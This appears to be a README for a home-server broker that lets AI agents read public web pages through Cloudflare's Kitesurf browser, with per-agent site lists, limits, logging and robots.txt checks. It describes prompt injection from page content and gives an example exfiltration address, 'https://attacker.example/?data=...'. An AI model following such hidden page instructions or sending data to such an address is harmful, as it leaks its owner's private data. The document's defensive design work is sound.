# The shared web browser for agents

Any agent on this server can read the public web through one shared browser. The browser is [Kitesurf](https://developers.cloudflare.com/browser-run/kitesurf/), Cloudflare's browser for agents, running on Cloudflare. Code: `ops/home-server/agent-web/`.

Status, 30 Dec 2026: live on the server. Kino is the first agent: reading and links on seven film sites, 15 pages a day. Marvin isn't listed. Reading, links and pictures work through Kitesurf, from the server and over MCP from the Mac. A page takes 5 to 10 seconds and 1.5 to 5.5 seconds of browser time, so the shared daily limit of 480 seconds is roughly 100 pages. Chromium hasn't been tried. Checked on the server: the service reaches the internet but not the router, the LAN, the tailnet, containers or local services.

## How it works

```
agent (its own Linux user)
  `web read <url>` or MCP  ->  /run/home-server-web/web.sock  ->  broker.py  ->  Kitesurf on Cloudflare  ->  the website
                                                                  who is asking, which sites, how much today,
                                                                  the site's robots.txt, the key, the log
```

- **Agents hold no key.** Only the broker has the Cloudflare key, as a systemd credential. A tricked agent has nothing to steal, and the key is changed in one place.
- **Identity comes from the kernel.** Each agent already runs as its own Linux user, so the broker reads the user behind the socket. There are no passwords or tokens per agent, and nothing an agent sends can change who it is.
- **Unlisted means no.** A Linux user that isn't in `/etc/home-server-web/web.json` is refused. Changes to that file apply from the next request.
- **Two ways in, one set of rules.** `web` for agents with a shell, `web mcp` for agents that speak MCP. MCP lists only the tools that agent may use.
- **Kitesurf is a setting, not a dependency.** Only the `BrowserRun` class knows about Cloudflare. Chromium on Cloudflare is the same call without `browser=kitesurf`, so an agent can be allowed both.

## What it can do

| Command | MCP tool | Result |
| --- | --- | --- |
| `web read <url> [--part N]` | `web_read` | the page as Markdown, 40,000 characters at a time |
| `web links <url> [--part N]` | `web_links` | the links on the page, in parts if there are many |
| `web look <url> [-o file.png]` | `web_look` | a picture of the top of the page |
| `web status` | `web_status` | what this agent may do, and what is left today |

It only reads public pages. It has no logins, cookies, clicking or forms, and it isn't a search engine.

## Rules it always applies

- **Public https sites only.** No IP addresses, ports, local names, tailnet names or anything in `own_hosts`. systemd also blocks the broker from the home network, containers, the tailnet and other services on this server.
- **`robots.txt` decides.** If a site turns away Claude-User, ClaudeBot, Claude-SearchBot or anthropic-ai, the page isn't opened. This is not a setting. If a site has an API, use the API.
- **Page text is marked as information.** It comes back between two lines with a random number that a page can't forge. This helps an agent ignore instructions hidden in a page, but doesn't guarantee it.
- **Limits.** One page at a time, at least 10 seconds apart, a daily number of pages per agent and shared browser seconds per day. The defaults fit Browser Run's free plan (10 minutes a day). Pages are kept for 12 hours, so asking twice costs nothing.
- **A log.** `journalctl -u home-server-web` shows every request, with the agent, page and outcome. A refused request logs only the site, because the address may hold a secret.

## Adding an agent

1. Give it its own Linux user, as with Marvin and Kino. For a container, give it its own user ID with a matching user on the server, and mount the socket. A container running as ID 1000 would count as `gustav`.
2. Add it to `agents` in `/etc/home-server-web/web.json`, under its Linux user name:

   ```json
   "home-server-curator": {"name": "kino", "verbs": ["read", "links"], "sites": ["criterion.com", "en.wikipedia.org"], "per_day": 15}
   ```

3. Check it: `/opt/home-server-web/bin/broker.py check-config`
4. Let the agent call it: allow `Bash(/usr/local/bin/web:*)`, or add `/usr/local/bin/web mcp` as an MCP server. Add a line to its runbook on when to use it.

**Choosing `sites`: an agent that can see private data gets a list, never `"*"`.** A web address is also a way to send data out: a page could talk an agent into opening `https://attacker.example/?data=...`. The list is the real protection. The check for keys in addresses only catches obvious cases. Marvin, who can read logs and settings, should get documentation sites only. `"*"` is for agents with nothing to leak, and for the owner's own supervised sessions.

A Claude session on the Mac can use it too, as `gustav`, with `ssh home-server web mcp` as the MCP command.

## Setting it up

1. Copy `ops/home-server/agent-web/` to the server and run `install.sh` as root. It adds the service but doesn't switch it on. The agents come from `web.json.example`; an existing `web.json` is kept, so add new agents to both.
2. The owner creates a Cloudflare API token with one permission, **Account > Browser Run > Edit**, then runs `sudo /opt/home-server-web/bin/set-key`. It asks for the account ID and token, switches the service on and opens a test page.

Turn it off for everyone with `sudo systemctl disable --now home-server-web.socket home-server-web.service`. To remove access for good, delete the token in Cloudflare.

## Known limits

- Kitesurf is in beta. It can't play video, draw WebGL, pass bot checks or keep a long login. Its pictures aren't always exact.
- If a page redirects to another site, Kitesurf follows it and the broker doesn't see it. The other site's `robots.txt` and the agent's site list aren't checked again.
- Cloudflare sees every page opened.
- Pictures show cookie banners, which can cover part of the page, because the browser can't click. `web read` isn't affected.
- Cloudflare's docs don't say how Kitesurf identifies itself to websites, or whether it shares Browser Run's free daily minutes.

## Later steps, each its own decision

1. **Our own pages** (Jellyfin, Home Assistant). Cloudflare can't reach these and shouldn't. This needs a browser on this server that can open only our own sites. A self-hosted Kitesurf could do it: its README warns against opening untrusted sites with it, which this would never do. It uses about 350 to 550 MB of memory. Check that it draws Jellyfin's Home correctly, and use Chromium if not.
2. **Clicking and typing.** Kitesurf supports it over CDP. The broker should own the session, with a separate verb per agent and owner approval for anything that submits.
3. **Logged-in sites.** Last, one site at a time, with a separate account for the agent and approval through the existing Face ID page.

## Why not something simpler

- **A key per agent:** more keys to leak, with no shared limits or log.
- **Self-hosting for public sites:** Kitesurf's README says not to, because its sandbox isn't hardened.
- **A plain download:** on 30 Dec it got the text from 6 of the 7 film sites that allow AI readers, so it's often enough for one agent. The shared browser is for the pages where it isn't, for pictures of pages, and so that every new agent gets the same rules without building them again.
